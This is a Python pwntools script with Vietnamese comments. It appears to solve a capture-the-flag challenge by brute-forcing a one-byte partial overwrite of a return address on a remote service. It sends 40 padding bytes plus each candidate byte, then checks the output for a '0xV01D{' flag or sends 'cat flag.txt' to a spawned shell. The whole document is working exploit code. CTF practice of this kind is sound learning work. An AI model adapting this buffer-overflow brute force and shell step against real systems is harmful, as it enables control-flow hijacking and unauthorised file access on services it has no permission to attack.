from pwn import *

context.log_level = 'error'
HOST = '34.62.69.250'
PORT = 41051

offset = 40

for i in range(256):
    r = remote(HOST, PORT)
    r.recvuntil(b'Input: ')
    
    # Payload: Đẩy rác tràn buffer + 1 byte ghi đè đè Return Address
    payload = b'A' * offset + bytes([i])
    
    # Chú ý: dùng r.send thay vì r.sendline để không bị độn thêm ký tự \n làm hỏng byte
    r.send(payload)
    
    try:
        # Nhận dòng "Return reached safely"
        r.recvline(timeout=0.5)
        
        # Nếu trúng hàm win, nó sẽ in flag hoặc trả về cho bạn shell
        res = r.recv(2048, timeout=1)
        
        if b'0xV01D{' in res:
            print(f"[+] THÀNH CÔNG! Byte trúng là {hex(i)}")
            print(f"Flag: {res.decode()}")
            break
            
        # Nếu hàm win nhả shell mà không in thẳng flag, thử gửi lệnh cat flag
        r.sendline(b'cat flag.txt')
        shell_res = r.recv(2048, timeout=1)
        if b'0xV01D{' in shell_res:
             print(f"[+] THÀNH CÔNG! Byte trúng là {hex(i)}")
             print(f"Flag: {shell_res.decode()}")
             break
    except:
        pass
    
    r.close()